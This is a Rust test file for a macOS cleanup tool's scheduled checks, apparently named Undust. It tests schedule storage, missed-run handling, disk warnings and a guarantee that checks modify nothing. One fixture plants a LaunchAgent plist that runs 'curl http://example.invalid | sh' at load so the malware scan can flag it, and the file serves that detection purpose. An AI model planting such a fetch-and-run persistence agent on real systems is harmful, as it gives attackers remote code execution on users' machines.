#![allow(clippy::disallowed_methods)]

use std::{
    fs,
    path::Path,
    sync::atomic::{AtomicBool, Ordering},
    time::Duration,
};

use super::{check::*, *};
use crate::{
    CancelToken, Catalog, Cleaner, Commands, FolderTrash, FullDiskAccess, InUseProbe, Journal,
    OpenPath, ScanOptions, Selection, SystemControl, Tier, Tools, Trash,
    audit::{Signature, SignatureProbe, Trust},
    malware::MalwarePlaces,
    network::Fetch,
    processes::{ProcessControl, ProcessKey},
    scan,
    stats::DiskSpace,
};

const DAY: Duration = Duration::from_secs(24 * 3600);

struct TestHome {
    _tmp: tempfile::TempDir,
    path: PathBuf,
}

impl TestHome {
    fn new() -> Self {
        let tmp = tempfile::tempdir().unwrap();
        let path = tmp.path().canonicalize().unwrap();
        Self { _tmp: tmp, path }
    }

    fn planner(&self) -> Planner {
        Planner::in_zone(&self.path, TimeZone::UTC)
    }

    fn add(&self, file: &str, contents: &[u8]) -> PathBuf {
        let path = self.path.join(file);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(&path, contents).unwrap();
        path
    }

    fn guard(&self) -> PathGuard {
        PathGuard::for_home(&self.path).unwrap()
    }
}

/// UTC, like the planners here.
fn at(text: &str) -> SystemTime {
    text.parse::<Timestamp>().unwrap().try_into().unwrap()
}

fn daily() -> Schedule {
    Schedule { frequency: Frequency::Daily, ..Schedule::default() }
}

#[test]
fn a_schedule_is_remembered() {
    let home = TestHome::new();
    let planner = home.planner();
    let now = at("2026-12-24T09:00:00Z");
    let status = planner.status(now).unwrap();
    assert_eq!(status.schedule, Schedule::default());
    assert!(!status.schedule.is_on() && !status.overdue && status.next_run_unix_ms.is_none());
    assert!(!home.path.join("Library").exists(), "looking writes nothing");

    let schedule = Schedule {
        frequency: Frequency::Monthly,
        time: "07:45".parse().unwrap(),
        weekday: Weekday::Sunday,
        day_of_month: 31,
        checks: Checks { malware: true, ..Checks::NONE },
        low_disk_bytes: 5 * GB,
    };
    planner.set(schedule, now).unwrap();
    let status = home.planner().status(now).unwrap();
    assert_eq!(status.schedule, schedule);
    let next = status.next_run_unix_ms.unwrap();
    assert_eq!(format_local(next, &TimeZone::UTC), "2026-12-31 07:45");
    let text = fs::read_to_string(planner.path(SETTINGS)).unwrap();
    for part in [r#""format": 1"#, r#""frequency": "monthly""#, r#""time": "07:45""#] {
        assert!(text.contains(part), "missing {part} in {text}");
    }
}

#[test]
fn nonsense_is_refused_and_a_damaged_file_can_be_replaced() {
    let home = TestHome::new();
    let planner = home.planner();
    let now = SystemTime::now();
    for wrong in [
        Schedule { day_of_month: 0, ..daily() },
        Schedule { day_of_month: 32, ..daily() },
        Schedule { low_disk_bytes: 5, ..daily() },
        Schedule { checks: Checks::NONE, ..daily() },
    ] {
        assert!(matches!(planner.set(wrong, now), Err(ScheduleError::Invalid(_))), "{wrong:?}");
    }
    assert!(!planner.path(SETTINGS).exists());

    planner.set(daily(), now).unwrap();
    let good = fs::read_to_string(planner.path(SETTINGS)).unwrap();
    for damaged in
        ["", "{", "{}", &good.replace("10:00", "25:00"), &good.replace("daily", "hourly")]
    {
        fs::write(planner.path(SETTINGS), damaged).unwrap();
        assert!(matches!(planner.schedule(), Err(ScheduleError::Damaged { .. })), "{damaged}");
        assert!(planner.take_due(now).is_err(), "nothing runs then");
        planner.set(daily(), now).unwrap();
        assert_eq!(planner.schedule().unwrap(), daily());
    }
    fs::write(planner.path(SETTINGS), good.replace("\"format\": 1", "\"format\": 2")).unwrap();
    assert!(matches!(planner.schedule(), Err(ScheduleError::NewerVersion(2))));
    assert!(planner.set(daily(), now).is_err(), "a newer Undust's file stays");
}

#[test]
fn a_run_starts_once_when_it_is_due() {
    let home = TestHome::new();
    let planner = home.planner();
    // After today's 10:00, which does not count as missed.
    planner.set(daily(), at("2026-12-24T12:00:00Z")).unwrap();
    for early in ["2026-12-24T12:00:00Z", "2026-12-25T09:59:59Z"] {
        assert!(!planner.take_due(at(early)).unwrap(), "{early}");
    }
    let due = at("2026-12-25T10:00:00Z");
    assert!(planner.status(due).unwrap().overdue);
    assert!(planner.take_due(due).unwrap());
    // Even if the run itself never ends, or the app starts again.
    assert!(!home.planner().take_due(due).unwrap());
    let status = planner.status(due).unwrap();
    assert!(!status.overdue);
    assert_eq!(status.last_run_unix_ms, unix_ms(due));
    assert_eq!(status.next_run_unix_ms, unix_ms(due + DAY));
}

#[test]
fn runs_missed_while_asleep_happen_once() {
    let home = TestHome::new();
    let planner = home.planner();
    let monday = at("2026-12-21T10:00:00Z");
    planner.set(daily(), monday).unwrap();
    // Closed on Monday, opened nine days later at 14:30.
    let wake = monday + 9 * DAY + Duration::from_secs(4 * 3600 + 1800);
    assert!(planner.take_due(wake).unwrap());
    for minutes in [0, 5, 60, 600] {
        let later = wake + Duration::from_secs(minutes * 60);
        assert!(!planner.take_due(later).unwrap(), "{minutes} minutes later");
    }
    // And then the usual rhythm again, not one from the time of the wake.
    assert_eq!(planner.status(wake).unwrap().next_run_unix_ms, unix_ms(monday + 10 * DAY));
    assert!(planner.take_due(monday + 10 * DAY).unwrap());
}

#[test]
fn a_changed_schedule_counts_from_now() {
    let home = TestHome::new();
    let planner = home.planner();
    planner.set(daily(), at("2026-12-24T09:00:00Z")).unwrap();
    // A minute after the time, but before the app looked.
    let now = at("2026-12-24T10:01:00Z");
    let other_checks = Schedule { low_disk_bytes: 50 * GB, day_of_month: 9, ..daily() };
    planner.set(other_checks, now).unwrap();
    assert!(planner.status(now).unwrap().overdue, "today's run is not lost");
    let earlier = Schedule { time: "08:00".parse().unwrap(), ..other_checks };
    planner.set(earlier, now).unwrap();
    assert!(!planner.take_due(now).unwrap(), "08:00 is over for today");
    assert!(planner.take_due(at("2026-12-25T08:00:00Z")).unwrap());

    planner.set(Schedule { frequency: Frequency::Off, ..earlier }, now).unwrap();
    let much_later = at("2027-12-25T08:00:00Z");
    assert!(!planner.take_due(much_later).unwrap());
    planner.set(earlier, much_later).unwrap();
    assert!(!planner.take_due(much_later).unwrap(), "nothing was missed while it was off");
}

#[test]
fn a_clock_that_was_wrong_does_not_stop_the_runs() {
    let home = TestHome::new();
    let planner = home.planner();
    let wrong = at("2031-01-01T10:00:00Z");
    planner.set(daily(), wrong).unwrap();
    assert!(planner.take_due(wrong + DAY).unwrap());
    let right = at("2026-12-24T09:00:00Z");
    assert!(!planner.take_due(right).unwrap());
    assert!(!planner.take_due(right + Duration::from_secs(60)).unwrap());
    assert!(planner.take_due(right + Duration::from_secs(3600)).unwrap());
}

#[test]
fn low_disk_space_is_said_once() {
    let home = TestHome::new();
    let planner = home.planner();
    let disk = |free_gb: u64, purgeable_gb: Option<u64>| {
        let space = DiskSpace {
            total_bytes: 500 * GB,
            free_bytes: free_gb * GB,
            purgeable_bytes: purgeable_gb.map(|gb| gb * GB),
        };
        DiskCheck::new(space, 20 * GB)
    };
    assert!(disk(19, None).is_low && disk(1, Some(18)).is_low);
    assert!(!disk(20, None).is_low && !disk(1, Some(19)).is_low, "macOS makes room by itself");

    let says = |disk| planner.warn_once(disk).unwrap().is_some();
    assert!(!says(disk(50, None)));
    assert!(says(disk(19, None)));
    assert!(!says(disk(10, None)), "the user knows");
    assert!(!says(disk(21, None)) && !says(disk(19, None)), "21 is not clearly more");
    assert!(!says(disk(22, None)));
    assert!(says(disk(19, None)));

    // A run that says it counts too.
    let space = Outcome::Done(disk(50, None));
    planner.finish(&CheckReport { disk_space: Some(space), ..CheckReport::default() }).unwrap();
    let space = Outcome::Done(disk(5, None));
    planner.finish(&CheckReport { disk_space: Some(space), ..CheckReport::default() }).unwrap();
    assert!(!says(disk(5, None)));
}

#[test]
fn the_disk_is_only_watched_if_the_user_wants_it() {
    let home = TestHome::new();
    let planner = home.planner();
    // Every disk has less than that, or the test would be about nothing.
    let limit = *LOW_DISK_RANGE.end();
    let look = |frequency, disk_space| {
        let checks = Checks { disk_space, smart_scan: true, ..Checks::NONE };
        let schedule = Schedule { frequency, checks, low_disk_bytes: limit, ..Schedule::default() };
        planner.set(schedule, SystemTime::now()).unwrap();
        planner.take_disk_warning().unwrap()
    };
    assert_eq!(look(Frequency::Off, true), None);
    assert_eq!(look(Frequency::Daily, false), None);
    assert!(!planner.path(STATE).exists());
    let real = DiskCheck::look(limit).unwrap();
    assert!(real.total_bytes >= real.free_bytes && real.free_bytes > 0);
    assert_eq!(look(Frequency::Daily, true).is_some(), real.is_low);
}

// MARK: Read-only

struct Unsigned;

impl SignatureProbe for Unsigned {
    fn check(&self, _: &Path) -> Signature {
        Signature::new(Trust::Unsigned)
    }
}

/// Nothing is in use, so nothing but the promise keeps Undust from cleaning. And while
/// the check runs, it tries everything that a check must never do.
struct Saboteur<'a> {
    home: &'a TestHome,
    tried: AtomicBool,
}

impl InUseProbe for Saboteur<'_> {
    fn running_processes(&self) -> io::Result<Vec<String>> {
        self.sabotage();
        Ok(Vec::new())
    }

    fn open_paths(&self) -> io::Result<Vec<OpenPath>> {
        Ok(Vec::new())
    }
}

impl Saboteur<'_> {
    fn sabotage(&self) {
        let guard = self.home.guard();
        assert!(Journal::open(guard.home()).is_err(), "no journal, so no cleanup");
        let item = guard.admit(&self.home.path.join(CACHE)).unwrap();
        assert!(FolderTrash::new(guard.home()).put(&item).is_err());
        assert!(crate::system_trash(guard.home()).put(&item).is_err());
        assert!(self.home.planner().set(daily(), SystemTime::now()).is_err());

        let mut child = std::process::Command::new("sleep").arg("60").spawn().unwrap();
        let pid = child.id() as i32;
        let key = ProcessKey { pid, started: crate::memory::process(pid).unwrap().started };
        let tools = Tools::in_dirs(guard.home(), [self.home.path.join("bin")]);
        for argv in [["brew", "--version"], ["brew", "--cache"]] {
            let argv = argv.map(String::from);
            let refused = tools.ask(&self.home.path.join("bin/brew"), &argv).unwrap_err();
            assert!(refused.contains("may only look"), "{refused}");
        }
        let control = SystemControl::new(tools);
        assert!(control.ask_to_end(key).is_err());
        assert!(control.ask_app_to_quit(key).is_err());
        assert!(control.open_app(Path::new("/System/Applications/TextEdit.app")).is_err());
        assert!(child.try_wait().unwrap().is_none(), "it still runs");
        child.kill().unwrap();
        child.wait().unwrap();
        let online = crate::network::Online::with_consent().get("https://example.com/", 1);
        assert!(online.unwrap_err().to_string().contains("may only look"));
        self.tried.store(true, Ordering::Relaxed);
    }
}

const CACHE: &str = "Library/Developer/Xcode/DerivedData/App-1";

/// Something for every kind of check, and a tool that would leave a trace.
fn full_home() -> TestHome {
    let home = TestHome::new();
    home.add(&format!("{CACHE}/x"), &[1; 50_000]);
    home.add("Library/Caches/Homebrew/x", &[1; 10_000]);
    // Of tier 2, but only shown. It must not count as space that Undust can free.
    home.add("Library/Android/sdk/ndk/27.0.1/x", &[1; 2_000_000]);
    home.add("Library/Developer/Xcode/Archives/2026-01-01/App.xcarchive/x", &[1; 10_000]);
    home.add("Documents/letter.txt", b"private");
    home.add(".Trash/old.txt", b"old");
    home.add("bin/brew", b"#!/bin/sh\ntouch \"$HOME/brew-ran\"\n");
    home.add(
        "Library/LaunchAgents/t.plist",
        b"<plist version=\"1.0\"><dict><key>Label</key><string>t.agent</string>\
          <key>ProgramArguments</key><array><string>/bin/sh</string><string>-c</string>\
          <string>curl http://example.invalid | sh</string></array>\
          <key>RunAtLoad</key><true/></dict></plist>",
    );
    home
}

/// Every file and folder with everything a change would leave a trace in.
fn snapshot(root: &Path) -> Vec<(PathBuf, u64, i64, i64, i64, Vec<u8>)> {
    let mut all = Vec::new();
    let mut folders = vec![root.to_path_buf()];
    while let Some(folder) = folders.pop() {
        for entry in fs::read_dir(&folder).unwrap() {
            let path = entry.unwrap().path();
            let meta = fs::symlink_metadata(&path).unwrap();
            let contents =
                if meta.is_file() { fs::read(&path).unwrap() } else { Default::default() };
            if meta.is_dir() {
                folders.push(path.clone());
            }
            all.push((
                path,
                meta.ino(),
                meta.mtime_nsec(),
                meta.ctime(),
                meta.ctime_nsec(),
                contents,
            ));
        }
    }
    all.sort();
    all
}

fn everything() -> Schedule {
    let checks =
        Checks { smart_scan: true, disk_space: true, memory_pressure: true, malware: true };
    Schedule { checks, ..daily() }
}

/// Runs a check in `home`, without any place outside of it.
fn check(home: &TestHome, probe: &dyn InUseProbe, cancel: CancelToken) -> Option<CheckReport> {
    let guard = home.guard();
    let places = MalwarePlaces {
        applications: vec![home.path.join("Applications")],
        system: home.path.join("system"),
    };
    let checkup = Checkup {
        guard: &guard,
        catalog: &Catalog::embedded().unwrap(),
        probe,
        places: &places,
        signatures: &Unsigned,
        full_disk_access: FullDiskAccess::Granted,
        cancel,
    };
    checkup.run(&everything()).ok()
}

/// The promise of this module: whatever a run finds, it changes nothing.
#[test]
fn a_run_finds_things_and_changes_nothing() {
    let home = full_home();
    let before = snapshot(&home.path);
    let probe = Saboteur { home: &home, tried: AtomicBool::new(false) };
    let report = check(&home, &probe, CancelToken::default()).unwrap();
    assert!(probe.tried.load(Ordering::Relaxed), "the probe was asked");
    assert_eq!(snapshot(&home.path), before);

    assert!(report.is_ok(), "{report:?}");
    let space = report.smart_scan.as_ref().unwrap().done().unwrap();
    assert!(space.reclaimable_bytes >= 60_000 && space.items >= 2, "{space:?}");
    assert!(space.reclaimable_bytes < 1_000_000 && !space.partial, "{space:?}");
    let malware = report.malware.as_ref().unwrap().done().unwrap();
    assert_eq!((malware.known_threats, malware.suspicious), (0, 1), "{malware:?}");
    assert_eq!(malware.names, ["t.agent"]);
    assert!(report.disk_space.as_ref().unwrap().done().unwrap().total_bytes > 0);
    assert!(report.memory_pressure.as_ref().unwrap().done().unwrap().used_bytes > 0);
    assert!(report.finished_unix_ms >= report.started_unix_ms && report.started_unix_ms > 0);

    // It can be kept and read again.
    let planner = home.planner();
    planner.finish(&report).unwrap();
    assert_eq!(planner.status(SystemTime::now()).unwrap().last_report, Some(report));

    // The same things would go if a user cleaned them, so the test is about something.
    let guard = home.guard();
    let catalog = Catalog::embedded().unwrap();
    let trash = FolderTrash::new(guard.home());
    let tools = Tools::in_dirs(guard.home(), []);
    let probe = Idle;
    let cleaner =
        Cleaner { catalog: &catalog, guard: &guard, probe: &probe, trash: &trash, tools: &tools };
    let options = ScanOptions { tools: tools.clone(), ..ScanOptions::new(guard.home()) };
    let found = scan(&catalog, &options, &probe).unwrap();
    let plan = cleaner
        .plan(&found, &Selection { tiers: vec![Tier::Safest, Tier::CheckFirst], rules: None });
    let mut journal = Journal::open(guard.home()).unwrap();
    let blocked =
        crate::read_only::read_only(|| cleaner.run(&plan, &mut journal, Commands::Allowed));
    assert!(blocked.is_ok_and(|report| report.moved.is_empty() && report.ran.is_empty()));
    assert!(home.path.join(CACHE).exists());
    let done = cleaner.run(&plan, &mut journal, Commands::Forbidden).unwrap();
    assert!(!done.moved.is_empty() && !home.path.join(CACHE).exists());
}

struct Idle;

impl InUseProbe for Idle {
    fn running_processes(&self) -> io::Result<Vec<String>> {
        Ok(Vec::new())
    }

    fn open_paths(&self) -> io::Result<Vec<OpenPath>> {
        Ok(Vec::new())
    }
}

/// The names of everything that changes something do not appear in the code of a check.
#[test]
fn the_code_of_a_check_knows_no_way_to_change_anything() {
    let code: Vec<&str> = include_str!("check.rs")
        .lines()
        .filter(|line| !line.trim_start().starts_with("//"))
        .collect();
    let code = code.join("\n");
    assert!(code.contains("read_only(|| self.look("), "everything happens in here");
    for name in [
        "Cleaner",
        "network",
        "Journal",
        "Trash",
        "SystemControl",
        "Tools",
        "Uninstaller",
        "Commands",
        "disk::",
        "std::fs",
        "std::process",
        "undo",
    ] {
        assert!(!code.contains(name), "{name} is in check.rs");
    }
}

#[test]
fn a_cancelled_run_has_no_result() {
    let home = full_home();
    let cancel = CancelToken::default();
    cancel.cancel();
    assert_eq!(check(&home, &Idle, cancel), None);
}

#[test]
fn only_what_was_asked_for_is_checked() {
    let home = full_home();
    let guard = home.guard();
    let checkup = Checkup {
        guard: &guard,
        catalog: &Catalog::embedded().unwrap(),
        probe: &Idle,
        places: &MalwarePlaces::new(guard.home()),
        signatures: &Unsigned,
        full_disk_access: FullDiskAccess::Unknown,
        cancel: CancelToken::default(),
    };
    let checks = Checks { memory_pressure: true, ..Checks::NONE };
    let report = checkup.run(&Schedule { checks, ..daily() }).unwrap();
    assert!(report.memory_pressure.is_some());
    assert!(report.smart_scan.is_none() && report.malware.is_none() && report.disk_space.is_none());
}
